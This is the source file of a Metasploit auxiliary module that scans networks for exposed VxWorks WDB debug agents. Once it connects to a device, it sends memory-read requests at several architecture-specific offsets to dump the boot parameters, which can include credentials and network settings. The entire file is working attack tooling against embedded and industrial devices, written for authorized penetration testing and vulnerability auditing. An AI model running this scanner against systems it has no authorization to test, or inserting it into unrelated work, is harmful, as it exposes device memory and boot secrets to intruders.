##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::WDBRPC
  include Msf::Auxiliary::Report
  include Msf::Auxiliary::Scanner

  def initialize
    super(
      'Name' => 'VxWorks WDB Agent Boot Parameter Scanner',
      'Description' => 'Scan for exposed VxWorks wdbrpc daemons and dump the boot parameters from memory',
      'Author' => 'hdm',
      'License' => MSF_LICENSE,
      'References' => [
        ['URL', 'http://blog.metasploit.com/2010/08/vxworks-vulnerabilities.html'],
        ['US-CERT-VU', '362332']
      ]
    )

    register_options(
      [
        OptInt.new('BATCHSIZE', [true, 'The number of hosts to probe in each set', 256]),
        Opt::RPORT(17185)
      ]
    )
  end

  # Define our batch size
  def run_batch_size
    datastore['BATCHSIZE'].to_i
  end

  # Operate on an entire batch of hosts at once
  def run_batch(batch)
    begin
      socks = {}
      @udp_socks = socks
      idx = 0

      batch.each do |ip|
        family = Rex::Socket.is_ipv6?(ip) ? :ipv6 : :ipv4
        udp_sock = socks[family]
        unless udp_sock
          udp_sock = Rex::Socket::Udp.create(
            {
              'LocalHost' => family == :ipv6 ? '::' : '0.0.0.0',
              'Context' => { 'Msf' => framework, 'MsfExploit' => self }
            }
          )
          add_socket(udp_sock)
          socks[family] = udp_sock
        end

        begin
          udp_sock.send(create_probe(ip), 0, ip, datastore['RPORT'].to_i)
        rescue ::Interrupt
          raise $!
        rescue ::Rex::HostUnreachable, ::Rex::ConnectionTimeout, ::Rex::ConnectionRefused
          nil
        end

        if (idx % 10 == 0)
          socks.each_value do |sock|
            while (r = sock.timed_recvfrom(65535, 0.01))
              parse_reply([r[0], r[1][3], r[1][1]])
            end
          end
        end

        idx += 1
      end

      cnt = 0
      del = 10.0
      deadline = Time.now.to_f + 15.0
      until socks.empty?
        remaining = deadline - Time.now.to_f
        break if remaining <= 0 || cnt > run_batch_size

        wait = [del, remaining].min
        fd_map = socks.values.to_h { |sock| [sock.fd, sock] }
        ready, = ::IO.select(fd_map.keys, nil, nil, wait)
        break unless ready

        # Read one datagram per ready socket per round so one family cannot exhaust cnt.
        ready.each do |fd|
          sock = fd_map[fd]
          r = sock.timed_recvfrom(65535, 0)
          next unless r

          parse_reply([r[0], r[1][3], r[1][1]])

          # Prevent an indefinite loop if the targets keep replying
          cnt += 1
          break if cnt > run_batch_size

          # Escape after 15 seconds regardless of batch size
          break if Time.now.to_f >= deadline

          del = 1.0
        end

        break if cnt > run_batch_size
      end
    rescue ::Interrupt
      raise $!
    rescue ::Exception => e
      print_status("Unknown error: #{e.class} #{e}")
    ensure
      socks&.each_value(&:close)
      @udp_socks = nil
    end
  end

  #
  # The response parsers
  #
  def parse_reply(pkt)
    return if not pkt[1]

    if (pkt[1] =~ /^::ffff:/)
      pkt[1] = pkt[1].sub(/^::ffff:/, '')
    end

    data = pkt[0]

    # Bare RPC response
    if data.length == 24
      ecode = data[20, 4].unpack("N")[0]
      emesg = "unknown"
      case ecode
      when 3
        # Should not be hit
        emesg = "Device requires the VxWorks 5 WDB protocol"
      when 5
        emesg = "Device failed to parse the probe"
      end

      print_status("#{pkt[1]} Error: code=#{ecode} #{emesg}")
      return
    end

    if data.length < 80
      print_status("#{pkt[1]}: Unknown response #{data.unpack("H*")[0]}")
      return
    end

    # Memory dump response
    if data[48, 64] =~ /^.{1,16}\(\d+,\d+\)/
      buff = data[48, data.length - 48]
      boot, left = buff.split("\x00", 2)
      print_good("#{pkt[1]}: BOOT> #{boot}")
      report_note(
        :host => pkt[1],
        :port => datastore['RPORT'],
        :proto => 'udp',
        :type => 'vxworks.bootline',
        :data => { :bootline => boot },
        :update => :unique_data
      )
      return
    end

    res = wdbrpc_parse_connect_reply(data)

    if res[:rt_membase]
      print_good("#{pkt[1]}: #{res[:rt_vers]} #{res[:rt_bsp_name]} #{res[:rt_bootline]}")

      report_note(
        :host => pkt[1],
        :port => datastore['RPORT'],
        :proto => 'udp',
        :type => 'vxworks.target_info',
        :data => res,
        :update => :unique
      )

      # Send the memory dump request for the bootline. Theoretically we can infer the correct
      # location from the cpu type and BSP name, but these are tough to categorize and there
      # is no harm in trying multiple offsets

      udp_sock = @udp_socks && @udp_socks[Rex::Socket.is_ipv6?(pkt[1]) ? :ipv6 : :ipv4]
      return unless udp_sock

      # Most common mapping is 0x700 (M68k, ARM, etc)
      udp_sock.send(wdbrpc_request_memread(res[:rt_membase] + 0x700, 512), 0, pkt[1], datastore['RPORT'].to_i)

      # PowerPC uses 0x4200
      udp_sock.send(wdbrpc_request_memread(res[:rt_membase] + 0x4200, 512), 0, pkt[1], datastore['RPORT'].to_i)

      # PC x86 uses 0x1200
      udp_sock.send(wdbrpc_request_memread(res[:rt_membase] + 0x1200, 512), 0, pkt[1], datastore['RPORT'].to_i)

      # SPARC-lite uses 0x600
      udp_sock.send(wdbrpc_request_memread(res[:rt_membase] + 0x600, 512), 0, pkt[1], datastore['RPORT'].to_i)
    end
  end

  def create_probe(ip)
    wdbrpc_request_connect(ip)
  end
end
